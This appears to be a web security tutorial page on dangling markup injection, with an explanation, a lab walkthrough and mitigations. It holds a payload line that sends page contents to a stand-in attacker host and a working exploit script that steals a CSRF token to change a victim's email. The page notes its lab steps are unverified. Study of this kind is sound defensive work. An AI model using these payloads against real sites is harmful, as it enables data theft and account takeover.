[Home](../README.md) / [All topics](README.md) / Browser attacks

# Dangling markup injection

> **In plain words:** An unfinished HTML tag swallows part of the page and sends it away.

You start a sentence and never finish it, so the listener takes everything that follows as part of it. Leave one HTML quote open and the browser does exactly that, then sends it all to you.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [How it works](#how-it-works) · [Labs](#labs) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (1)</b></summary>

1. [Very strict CSP](#lab-very-strict-csp)

</details>

## So, what is it?

This technique captures data from a page when full XSS is not possible, for example because of filters or CSP.

## Impact: why should you care?

One missing quote is enough:

- CSRF tokens are stolen, which allows actions as the victim.
- Private text on the page, such as emails or financial data, leaks.
- It can work even where scripts are blocked.

## How it works

1. The app does not filter `>` or `"`, so an attacker can leave the attribute with `">`.
2. The attacker adds an image tag and does not close its address:

```html
"><img src='//attacker-website.com?
```

3. The browser keeps reading until the next single quote.
4. Everything in between becomes part of the URL and is sent to the attacker.

The captured text may include CSRF tokens, emails or financial data.

## Labs

This is a tricky one, so read the code once before you run it.

### Lab: Very strict CSP

**Your goal:** Change the victim's email address although no outside scripts or images are allowed.

**The method:** Add a button to the page's own form. When the victim clicks it, the form, including its CSRF token, goes to your server. Your page then uses the token.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Log in and see that the `email` value in the URL appears in the form. Closing the quote works.
2. Notice that the CSP does not limit where forms are sent, because `form-action` is missing.
3. Put this on the exploit server:

```html
<body>
<script>
const lab = "https://YOUR-LAB-ID.web-security-academy.net/";
const server = "https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit";
const csrf = new URL(location).searchParams.get('csrf');

if (csrf) {
  const form = document.createElement('form');
  form.method = 'POST';
  form.action = lab + 'my-account/change-email';
  for (const [name, value] of [['email', 'hacker@evil-user.net'], ['csrf', csrf]]) {
    const field = document.createElement('input');
    field.name = name;
    field.value = value;
    form.append(field);
  }
  document.body.append(form);
  form.submit();
} else {
  location = lab + `my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${server}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
```

4. Deliver it. The victim clicks **Click me**, the token arrives, and the page changes the email address.

Further reading: PortSwigger's [research on evading CSP](https://portswigger.net/research/evading-csp-with-dom-based-dangling-markup).

## Mitigation: how do we fix it?

Close the quotes, close the case:

- Encode output, especially `<`, `>` and quotes.
- Limit images, links and forms in the CSP with `img-src`, `base-uri` and `form-action`.
- Keep secrets out of pages that display user input.

---

### Before you go

Clever, isn't it? Next, a page about cute cats and bank accounts.

Previous: [Content Security Policy (CSP)](21-content-security-policy.md) | Next: [Cross-site request forgery (CSRF)](23-csrf.md)
